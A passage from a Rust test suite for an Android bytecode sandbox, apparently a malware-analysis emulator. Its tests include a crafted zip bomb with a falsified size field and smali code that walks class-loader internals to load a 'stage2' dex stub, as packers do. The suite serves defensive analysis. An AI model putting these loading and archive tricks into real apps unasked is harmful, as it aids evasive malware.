    invoke-virtual {v0}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0
    const-string v1, "test.W13ClinitTarget"
    invoke-static {v1, p0, v0}, Ljava/lang/Class;->forName(Ljava/lang/String;ZLjava/lang/ClassLoader;)Ljava/lang/Class;
    if-eqz p0, :ret_zero
    sget v2, Ltest/W13ClinitTarget;->ran:I
    return v2
    :ret_zero
    const/4 v2, 0x0
    return v2
.end method

.method public static checkAncestorAndBaseApkShadow([B)Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "|"

    # 1. Write regular file /tmp/a, then attempt to open /tmp/a/b -> FileNotFoundException
    new-instance v2, Ljava/io/FileOutputStream;
    const-string v3, "/tmp/a"
    invoke-direct {v2, v3}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    const/16 v3, 0x41
    invoke-virtual {v2, v3}, Ljava/io/FileOutputStream;->write(I)V
    invoke-virtual {v2}, Ljava/io/FileOutputStream;->close()V

    :try_start
    new-instance v2, Ljava/io/FileOutputStream;
    const-string v3, "/tmp/a/b"
    invoke-direct {v2, v3}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    const-string v3, "unexpected-ok"
    :try_end
    .catch Ljava/io/FileNotFoundException; {:try_start .. :try_end} :catch_fnf
    goto :after_anc
    :catch_fnf
    const-string v3, "ancestor-fnf"
    :after_anc
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 2. Write /tmp/base.apk in VFS and open with ZipFile -> must read VFS ZIP, NOT host APK!
    const-string v2, "/tmp/base.apk"
    new-instance v3, Ljava/io/FileOutputStream;
    invoke-direct {v3, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v3, p0}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V

    new-instance v3, Ljava/util/zip/ZipFile;
    invoke-direct {v3, v2}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V
    const-string v4, "vfs-only.txt"
    invoke-virtual {v3, v4}, Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v4
    const/16 v5, 0x20
    new-array v5, v5, [B
    invoke-virtual {v4, v5}, Ljava/io/InputStream;->read([B)I
    move-result v6
    new-instance v2, Ljava/lang/String;
    const/4 v3, 0x0
    invoke-direct {v2, v5, v3, v6}, Ljava/lang/String;-><init>([BII)V
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static checkThreadOverrideStart()I
    .registers 3
    new-instance v0, Ltest/W13Task;
    const/4 v1, 0x1
    invoke-direct {v0, v1}, Ltest/W13Task;-><init>(I)V
    new-instance v1, Ltest/W13OverrideThread;
    invoke-direct {v1, v0}, Ltest/W13OverrideThread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v1}, Ljava/lang/Thread;->start()V
    sget v2, Ltest/W13OverrideThread;->hit:I
    return v2
.end method

.method public static checkBaosWriteTo()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V
    const-string v1, "baos-to-fos"
    invoke-virtual {v1}, Ljava/lang/String;->getBytes()[B
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/io/ByteArrayOutputStream;->write([B)V

    const-string v2, "/tmp/wt.bin"
    new-instance v3, Ljava/io/FileOutputStream;
    invoke-direct {v3, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0, v3}, Ljava/io/ByteArrayOutputStream;->writeTo(Ljava/io/OutputStream;)V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V

    new-instance v3, Ljava/io/FileInputStream;
    invoke-direct {v3, v2}, Ljava/io/FileInputStream;-><init>(Ljava/lang/String;)V
    const/16 v4, 0x20
    new-array v4, v4, [B
    invoke-virtual {v3, v4}, Ljava/io/FileInputStream;->read([B)I
    move-result v5
    new-instance v2, Ljava/lang/String;
    const/4 v1, 0x0
    invoke-direct {v2, v4, v1, v5}, Ljava/lang/String;-><init>([BII)V
    return-object v2
.end method
"#;

#[test]
fn w13_audit_zip_bomb_vfs_alias_reflection_and_clinit() {
    with_smali(
        &[
            ("W13ClinitTarget.smali", W13_AUDIT_CLINIT_TARGET_SMALI),
            ("W13Task.smali", W13A_RUNNABLE_SMALI),
            ("W13OverrideThread.smali", W13_AUDIT_SUBCLASS_SMALI),
            ("W13Audit.smali", W13_AUDIT_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);

            // 1. Zip-bomb fails with Reason::Budget (uncatchable by try-catch) rather than ZipException.
            let bomb_data = vec![b'Z'; 256 * 1024];
            let mut bomb_zip = build_deflate_zip("bomb.bin", &bomb_data);
            // Lie about uncompressed_size in CD so miniz_oxide hits HasMoreOutput during inflate.
            let cd_pos = bomb_zip
                .windows(4)
                .position(|w| w == [0x50, 0x4b, 0x01, 0x02])
                .expect("CD header");
            bomb_zip[cd_pos + 24..cd_pos + 28].copy_from_slice(&16u32.to_le_bytes());

            let m_bomb = find_method(
                p,
                "Ltest/W13Audit;",
                "tryZipBombCaught",
                "([B)Ljava/lang/String;",
            );
            let mut req_bomb = base_req(
                m_bomb,
                vec![WireValue::Array(WireArray::Byte(
                    bomb_zip.iter().map(|&b| b as i8).collect(),
                ))],
            );
            req_bomb.max_fuel = 10_000;
            let rep_bomb = eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_bomb));
            assert_eq!(
                rep_bomb.response.status,
                EvalStatus::Refused,
                "zip bomb must refuse with Budget (never caught as ZipException): {rep_bomb:?}"
            );
            assert!(
                rep_bomb
                    .response
                    .refusal
                    .as_deref()
                    .is_some_and(|r| r.contains("budget") || r.contains("Budget")),
                "expected budget refusal, got {:?}",
                rep_bomb.response.refusal
            );

            // 2. File("stage2.dex").getAbsolutePath() & /data/data/<pkg> <-> /data/user/0/<pkg> aliasing.
            let mut apk_entries = HashMap::new();
            apk_entries.insert("host-only.txt".to_owned(), b"from-host-apk".to_vec());
            let apk_ctx = W13ApkCtx {
                pkg: "com.acme.audit".to_owned(),
                raw_resources: HashMap::new(),
                apk_entries,
            };
            let ctx_arg = WireValue::Unknown {
                ty: "Landroid/content/Context;".into(),
                receiver: false,
            };
            let m_alias = find_method(
                p,
                "Ltest/W13Audit;",
                "checkFileAbsAndAlias",
                "(Landroid/content/Context;)Ljava/lang/String;",
            );
            let rep_alias = eval_sandbox_report(
                p,
                &lift,
                None,
                Some(&apk_ctx),
                SandboxRequest::new(base_req(m_alias, vec![ctx_arg])),
            );
            assert_eq!(
                rep_alias.response.status,
                EvalStatus::Returned,
                "{rep_alias:?}"
            );
            assert_eq!(
                wire_text(rep_alias.response.value.as_ref().unwrap()),
                "/data/user/0/com.acme.audit/files/stage2.dex|aliased-ok"
            );

            // 3. Field.set on public final without setAccessible(true) throws IllegalAccessException
            //    (EvalStatus::Threw when uncaught, catchable by try-catch via Field.setInt too!).
            let m_final_uncaught =
                find_method(p, "Ltest/W13Audit;", "setPublicFinalUncaught", "()V");
            let rep_final = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_final_uncaught, vec![])),
            );
            assert_eq!(
                rep_final.response.status,
                EvalStatus::Threw,
                "{rep_final:?}"
            );
            assert_eq!(
                rep_final.response.threw_class.as_deref(),
                Some("Ljava/lang/IllegalAccessException;")
            );

            let m_final_caught = find_method(
                p,
                "Ltest/W13Audit;",
                "setPublicFinalCaught",
                "()Ljava/lang/String;",
            );
            let rep_caught = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_final_caught, vec![])),
            );
            assert_eq!(
                rep_caught.response.status,
                EvalStatus::Returned,
                "{rep_caught:?}"
            );
            assert_eq!(
                wire_text(rep_caught.response.value.as_ref().unwrap()),
                "caught-iae"
            );

            // 4. Field.set(null, wrongType) validates receiver BEFORE converting value -> NPE!
            let m_npe = find_method(p, "Ltest/W13Audit;", "setNullWrongType", "()V");
            let rep_npe = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_npe, vec![])),
            );
            assert_eq!(rep_npe.response.status, EvalStatus::Threw, "{rep_npe:?}");
            assert_eq!(
                rep_npe.response.threw_class.as_deref(),
                Some("Ljava/lang/NullPointerException;")
            );

            // 5. Class.forName(cls, true, loader) triggers <clinit>; initialize=false does NOT.
            let m_forname = find_method(p, "Ltest/W13Audit;", "forName3Clinit", "(Z)I");
            let rep_no_init = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_forname, vec![WireValue::Boolean(false)])),
            );
            assert_eq!(
                rep_no_init.response.status,
                EvalStatus::Returned,
                "{rep_no_init:?}"
            );
            assert!(
                !rep_no_init
                    .response
                    .mutated_statics
                    .iter()
                    .any(|s| &*s.field == "Ltest/W13ClinitTarget;->ran:I"),
                "forName(..., false, ...) must NOT run <clinit>: {:?}",
                rep_no_init.response.mutated_statics
            );

            let rep_init = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_forname, vec![WireValue::Boolean(true)])),
            );
            assert_eq!(
                rep_init.response.status,
                EvalStatus::Returned,
                "{rep_init:?}"
            );
            assert_eq!(rep_init.response.value, Some(WireValue::Int(42)));

            // 6. VFS regular-file ancestor rejection (/tmp/a then /tmp/a/b) and VFS /tmp/base.apk
            //    not shadowed by host APK.
            let vfs_zip = build_deflate_zip("vfs-only.txt", b"from-vfs-base-apk");
            let m_anc = find_method(
                p,
                "Ltest/W13Audit;",
                "checkAncestorAndBaseApkShadow",
                "([B)Ljava/lang/String;",
            );
            let rep_anc = eval_sandbox_report(
                p,
                &lift,
                None,
                Some(&apk_ctx),
                SandboxRequest::new(base_req(
                    m_anc,
                    vec![WireValue::Array(WireArray::Byte(
                        vfs_zip.iter().map(|&b| b as i8).collect(),
                    ))],
                )),
            );
            assert_eq!(rep_anc.response.status, EvalStatus::Returned, "{rep_anc:?}");
            assert_eq!(
                wire_text(rep_anc.response.value.as_ref().unwrap()),
                "ancestor-fnf|from-vfs-base-apk"
            );

            // 7. Thread.start() invokes overridden run() even when constructed with super(Runnable).
            let m_thread = find_method(p, "Ltest/W13Audit;", "checkThreadOverrideStart", "()I");
            let rep_thread = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_thread, vec![])),
            );
            assert_eq!(
                rep_thread.response.status,
                EvalStatus::Returned,
                "{rep_thread:?}"
            );
            assert_eq!(rep_thread.response.value, Some(WireValue::Int(10)));

            // 8. ByteArrayOutputStream.writeTo(OutputStream) transfers bytes into FileOutputStream.
            let m_wt = find_method(
                p,
                "Ltest/W13Audit;",
                "checkBaosWriteTo",
                "()Ljava/lang/String;",
            );
            let rep_wt = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_wt, vec![])),
            );
            assert_eq!(rep_wt.response.status, EvalStatus::Returned, "{rep_wt:?}");
            assert_eq!(
                wire_text(rep_wt.response.value.as_ref().unwrap()),
                "baos-to-fos"
            );
        },
    )
    .expect("smali test ran");
}

// =============================================================================
// Wave 14A-1: ART ClassLoader -> DexPathList -> DexFile, ActivityThread,
//             UserHandle, and JniBridgeHost::take_artifacts() merge
// =============================================================================

const W14A_HELPER_SMALI: &str = r"
.class public Ltest/W14aExtra;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
";

const W14A_STAGE2_SMALI: &str = r"
.class public Lstage2/Payload;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
";

const W14A_ART_SMALI: &str = r#"
.class public Ltest/W14aArt;
.super Ljava/lang/Object;

.method public static walkClassLoaderGraph(Landroid/content/Context;)Ljava/lang/String;
    .registers 11
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0

    # Reflect BaseDexClassLoader.pathList -> DexPathList
    const-string v1, "dalvik.system.BaseDexClassLoader"
    invoke-static {v1}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v1
    const-string v2, "pathList"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v1
    const/4 v2, 0x1
    invoke-virtual {v1, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v1, v0}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1

    # Reflect DexPathList.dexElements -> Element[]
    invoke-virtual {v1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v3
    const-string v4, "dexElements"
    invoke-virtual {v3, v4}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v3
    invoke-virtual {v3, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v3, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v3
    check-cast v3, [Ljava/lang/Object;
    const/4 v4, 0x0
    aget-object v3, v3, v4

    # Reflect Element.dexFile -> DexFile
    invoke-virtual {v3}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v4
    const-string v5, "dexFile"
    invoke-virtual {v4, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v4
    invoke-virtual {v4, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v4, v3}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Ldalvik/system/DexFile;

    # Reflect DexFile.mFileName and DexFile.mCookie
    invoke-virtual {v4}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v5
    const-string v6, "mFileName"
    invoke-virtual {v5, v6}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v6
    invoke-virtual {v6, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v6, v4}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6
    check-cast v6, Ljava/lang/String;

    const-string v7, "mCookie"
    invoke-virtual {v5, v7}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v7
    invoke-virtual {v7, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v7, v4}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v7
    check-cast v7, [J
    array-length v7, v7

    # Also verify direct iget on DexFile.mFileName
    iget-object v8, v4, Ldalvik/system/DexFile;->mFileName:Ljava/lang/String;

    # Enumerate DexFile.entries()
    invoke-virtual {v4}, Ldalvik/system/DexFile;->entries()Ljava/util/Enumeration;
    move-result-object v5
    new-instance v9, Ljava/lang/StringBuilder;
    invoke-direct {v9}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v6, "|iget="
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v6, "|cookieLen="
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v9, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v6, "|entries="
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :loop
    invoke-interface {v5}, Ljava/util/Enumeration;->hasMoreElements()Z
    move-result v6
    if-eqz v6, :done
    invoke-interface {v5}, Ljava/util/Enumeration;->nextElement()Ljava/lang/Object;
    move-result-object v6
    check-cast v6, Ljava/lang/String;
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v6, ","
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    goto :loop

    :done
    # Calling nextElement() once more must throw NoSuchElementException
    :try_start
    invoke-interface {v5}, Ljava/util/Enumeration;->nextElement()Ljava/lang/Object;
    const-string v6, "no-throw"
    :try_end
    .catch Ljava/util/NoSuchElementException; {:try_start .. :try_end} :caught_nsee
    goto :after_nsee
    :caught_nsee
    const-string v6, "nsee-ok"
    :after_nsee
    invoke-virtual {v9, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static readVfsDexEntries([B)Ljava/lang/String;
    .registers 6
    const-string v0, "/tmp/stage2.dex"
    new-instance v1, Ljava/io/FileOutputStream;
    invoke-direct {v1, v0}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1, p0}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v1}, Ljava/io/FileOutputStream;->close()V

    new-instance v1, Ldalvik/system/DexFile;
    invoke-direct {v1, v0}, Ldalvik/system/DexFile;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1}, Ldalvik/system/DexFile;->getName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v1}, Ldalvik/system/DexFile;->entries()Ljava/util/Enumeration;
    move-result-object v3

    new-instance v4, Ljava/lang/StringBuilder;
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, ":"
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :loop
    invoke-interface {v3}, Ljava/util/Enumeration;->hasMoreElements()Z
    move-result v2
    if-eqz v2, :done
    invoke-interface {v3}, Ljava/util/Enumeration;->nextElement()Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Ljava/lang/String;
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    goto :loop

    :done
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static checkActivityThreadAndUserHandle()Ljava/lang/String;
    .registers 7
    invoke-static {}, Landroid/app/ActivityThread;->currentActivityThread()Landroid/app/ActivityThread;
    move-result-object v0
    invoke-static {}, Landroid/app/ActivityThread;->currentPackageName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0}, Landroid/app/ActivityThread;->getInitialApplication()Landroid/app/Application;
    move-result-object v2
    invoke-virtual {v2}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v2
    invoke-static {}, Landroid/app/ActivityThread;->currentApplication()Landroid/app/Application;
    move-result-object v3
    invoke-virtual {v3}, Landroid/content/Context;->getPackageCodePath()Ljava/lang/String;
    move-result-object v3
    invoke-static {}, Landroid/os/UserHandle;->myUserId()I
    move-result v4
    const v5, 0x3112a
    invoke-static {v5}, Landroid/os/UserHandle;->getUserId(I)I
    move-result v5

    new-instance v6, Ljava/lang/StringBuilder;
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static native interface5(Ldalvik/system/DexFile;Ljava/lang/ClassLoader;)Ljava/lang/String;
.end method

.method public static callNativeInterface5(Landroid/content/Context;)Ljava/lang/String;
    .registers 6
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0
    const-string v1, "dalvik.system.BaseDexClassLoader"
    invoke-static {v1}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v1
    const-string v2, "pathList"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v1
    const/4 v2, 0x1
    invoke-virtual {v1, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v1, v0}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v3
    const-string v4, "dexElements"
    invoke-virtual {v3, v4}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v3
    invoke-virtual {v3, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v3, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, [Ljava/lang/Object;
    const/4 v3, 0x0
    aget-object v1, v1, v3
    invoke-virtual {v1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v3
    const-string v4, "dexFile"
    invoke-virtual {v3, v4}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v3
    invoke-virtual {v3, v2}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v3, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Ldalvik/system/DexFile;

    invoke-static {v1, v0}, Ltest/W14aArt;->interface5(Ldalvik/system/DexFile;Ljava/lang/ClassLoader;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static pureFoldActivityThread()Ljava/lang/String;
    .registers 1
    invoke-static {}, Landroid/app/ActivityThread;->currentPackageName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static pureFoldUserHandle()I
    .registers 1
    invoke-static {}, Landroid/os/UserHandle;->myUserId()I
    move-result v0
    return v0
.end method

.method public static pureFoldForNameDexPathList()Ljava/lang/Class;
    .registers 1
    const-string v0, "dalvik.system.DexPathList"
    invoke-static {v0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    return-object v0
.end method

.method public static pureFoldDexFileLoad()Ldalvik/system/DexFile;
    .registers 3
    const-string v0, "/tmp/x.dex"
    const-string v1, "/tmp/x.odex"
    const/4 v2, 0x0
    invoke-static {v0, v1, v2}, Ldalvik/system/DexFile;->loadDex(Ljava/lang/String;Ljava/lang/String;I)Ldalvik/system/DexFile;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w14a_art_classloader_dexpathlist_dexfile_entries_and_activity_thread() {
    let stage2_dex =
        assemble(&[("Payload.smali", W14A_STAGE2_SMALI)], 28).expect("stage2 smali assembled");
    with_smali(
        &[
            ("W14aExtra.smali", W14A_HELPER_SMALI),
            ("W14aArt.smali", W14A_ART_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let apk_ctx = W13ApkCtx {
                pkg: "com.test.app".to_owned(),
                raw_resources: HashMap::new(),
                apk_entries: HashMap::new(),
            };
            let ctx_arg = WireValue::Unknown {
                ty: "Landroid/content/Context;".into(),
                receiver: false,
            };

            // 1. Walk Context.getClassLoader() -> pathList -> dexElements[0] -> dexFile ->
            //    mFileName (reflection + direct iget), mCookie (long[]), and entries() enumeration.
            let m_walk = find_method(
                p,
                "Ltest/W14aArt;",
                "walkClassLoaderGraph",
                "(Landroid/content/Context;)Ljava/lang/String;",
            );
            let rep_walk = eval_sandbox_report(
                p,
                &lift,
                None,
                Some(&apk_ctx),
                SandboxRequest::new(base_req(m_walk, vec![ctx_arg])),
            );
            assert_eq!(
                rep_walk.response.status,
                EvalStatus::Returned,
                "{rep_walk:?}"
            );
            let text = wire_text(rep_walk.response.value.as_ref().unwrap());
            let apk = test_app_base_apk();
            assert!(
                text.starts_with(&format!("{apk}|iget={apk}|cookieLen=2|entries=")),
                "unexpected walk output: {text}"
            );
            assert!(
                text.contains("test.W14aArt,") && text.contains("test.W14aExtra,"),
                "expected program class binary names in entries(): {text}"
            );
            assert!(
                text.ends_with("nsee-ok"),
                "expected NoSuchElementException after exhaustion: {text}"
            );

            // 2. DexFile.<init>(vfsDexPath) parses real class names from a supplied VFS DEX file.
            let m_vfs = find_method(
                p,
                "Ltest/W14aArt;",
                "readVfsDexEntries",
                "([B)Ljava/lang/String;",
            );
            let rep_vfs = eval_sandbox_report(
                p,
                &lift,
                None,
                Some(&apk_ctx),
                SandboxRequest::new(base_req(
                    m_vfs,
                    vec![WireValue::Array(WireArray::Byte(
                        stage2_dex.iter().map(|&b| b as i8).collect(),
                    ))],
                )),
            );
            assert_eq!(rep_vfs.response.status, EvalStatus::Returned, "{rep_vfs:?}");
            assert_eq!(
                wire_text(rep_vfs.response.value.as_ref().unwrap()),
                "/tmp/stage2.dex:stage2.Payload"
            );

            // 3. ActivityThread & UserHandle.
            let m_at = find_method(
                p,
                "Ltest/W14aArt;",
                "checkActivityThreadAndUserHandle",
                "()Ljava/lang/String;",
            );
            let rep_at = eval_sandbox_report(
                p,
                &lift,
                None,
                Some(&apk_ctx),
                SandboxRequest::new(base_req(m_at, vec![])),
            );
            assert_eq!(rep_at.response.status, EvalStatus::Returned, "{rep_at:?}");
            assert_eq!(
                wire_text(rep_at.response.value.as_ref().unwrap()),
                format!("com.test.app|com.test.app|{}|0|2", test_app_base_apk())
            );
        },
    )
    .expect("smali test ran");
}

#[test]
fn w14a_jni_bridge_art_dexfile_entries_and_bridge_take_artifacts() {
    struct ArtDexFileBridge {
        recovered: std::cell::RefCell<Vec<dexrs_plugin::EvalArtifact>>,
    }

    impl JniBridgeHost for ArtDexFileBridge {
        fn load_library(
            &self,
            _name_or_path: &str,
            _is_path: bool,
            _vm: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            assert_eq!(call.name, "interface5");
            let dex_file = &call.args[0];
            let cl = &call.args[1];

            // Walk ClassLoader -> pathList -> dexElements -> [0].dexFile via JniVmView!
            let path_list = vm.get_field(
                "Ldalvik/system/BaseDexClassLoader;",
                "pathList",
                "Ldalvik/system/DexPathList;",
                false,
                Some(cl),
            )?;
            let dex_elements = vm.get_field(
                "Ldalvik/system/DexPathList;",
                "dexElements",
                "[Ldalvik/system/DexPathList$Element;",
                false,
                Some(&path_list),
            )?;
            let first_elem = match dex_elements {
                WireValue::Array(WireArray::Ref { items, .. }) => items[0].clone(),
                other => panic!("expected WireArray::Ref for dexElements, got {other:?}"),
            };
            let elem_dex_file = vm.get_field(
                "Ldalvik/system/DexPathList$Element;",
                "dexFile",
                "Ldalvik/system/DexFile;",
                false,
                Some(&first_elem),
            )?;

            // Read mFileName and mCookie from DexFile via JniVmView!
            let file_name = vm.get_field(
                "Ldalvik/system/DexFile;",
                "mFileName",
                "Ljava/lang/String;",
                false,
                Some(dex_file),
            )?;
            let cookie = vm.get_field(
                "Ldalvik/system/DexFile;",
                "mCookie",
                "Ljava/lang/Object;",
                false,
                Some(&elem_dex_file),
            )?;
            let cookie_len = match cookie {
                WireValue::Array(WireArray::Long(v)) => {
                    assert!(v.len() >= 2 && v[1] != 0, "expected non-zero cookie: {v:?}");
                    v.len()
                }
                other => panic!("expected long[] for mCookie, got {other:?}"),
            };

